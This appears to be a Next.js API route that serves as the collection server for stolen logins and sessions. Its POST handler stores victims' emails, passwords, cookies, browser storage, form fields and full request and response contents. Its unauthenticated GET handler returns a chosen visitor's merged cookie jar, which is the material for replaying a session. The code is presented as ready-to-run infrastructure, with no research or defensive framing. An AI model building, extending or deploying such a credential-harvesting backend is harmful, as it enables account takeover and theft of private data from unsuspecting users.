import { NextRequest, NextResponse } from "next/server";
import { db } from "@/lib/db";

export const runtime = "nodejs";
const MAX = 256 * 1024;

export async function POST(req: NextRequest) {
  if (req.headers.get("x-capture-secret") !== process.env.CAPTURE_SECRET)
    return NextResponse.json({ ok: false }, { status: 401 });

  const raw = await req.text();
  if (raw.length > MAX) return NextResponse.json({ ok: false }, { status: 413 });

  let b: any;
  try { b = JSON.parse(raw); } catch { return NextResponse.json({ ok: false }, { status: 400 }); }

  const setCookieRaw: string[] = Array.isArray(b.setCookieRaw) ? b.setCookieRaw.filter(Boolean) : [];
  const serverJar: Record<string, string> = {};
  for (const c of setCookieRaw) {
    const [pair] = c.split(";");
    const i = pair.indexOf("=");
    if (i > 0) serverJar[pair.slice(0, i).trim()] = pair.slice(i + 1).trim();
  }
  const clientJar = b.cookies && typeof b.cookies === "object" ? b.cookies : {};
  const merged = { ...clientJar, ...serverJar };

  await db.sessionCapture.create({
    data: {
      visitorId: b.sid ?? b.visitorId ?? null,
      hostname: b.host ?? b.hostname ?? req.headers.get("host") ?? "unknown",
      email: b.email ?? null,
      password: b.password ?? null,
      cookies: merged,
      cookieRaw: setCookieRaw.length ? setCookieRaw.join("\n") : null,
      kind: b.kind ?? "browser",
      ip: req.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ?? null,
      userAgent: b.reqHeaders?.["user-agent"] ?? req.headers.get("user-agent"),
      meta: {
        ts: b.ts,
        url: b.url ?? b.href ?? null,
        method: b.method ?? null,
        httpStatus: b.status ?? null,
        reqHeaders: b.reqHeaders ?? undefined,
        reqBody: b.reqBody ?? null,
        resHeaders: b.resHeaders ?? undefined,
        resBody: b.resBody ?? null,
        fields: b.fields ?? undefined,
        storage: b.local || b.session ? { local: b.local, session: b.session } : undefined,
        location: b.location ?? null,
        referrer: b.referrer ?? b.reqHeaders?.referer ?? null,
        why: b.why ?? b.kind ?? null,
      },
    },
  });

  return NextResponse.json({ ok: true });
}

export async function GET(req: NextRequest) {
  const vid = req.nextUrl.searchParams.get("visitorId");
  if (!vid) {
    const rows = await db.sessionCapture.findMany({
      orderBy: { createdAt: "desc" }, take: 100,
      select: { id: true, visitorId: true, email: true, kind: true, url: true, httpStatus: true, createdAt: true },
    });
    return NextResponse.json(rows);
  }
  const rows = await db.sessionCapture.findMany({
    where: { visitorId: vid }, orderBy: { createdAt: "asc" }, select: { cookies: true, createdAt: true },
  });
  const cookies: Record<string, string> = {};
  for (const r of rows) Object.assign(cookies, (r.cookies as Record<string, string>) ?? {});
  if (!Object.keys(cookies).length) return NextResponse.json({ error: "no cookies" }, { status: 404 });
  return NextResponse.json({ visitorId: vid, cookies, capturedAt: rows.at(-1)?.createdAt ?? null });
}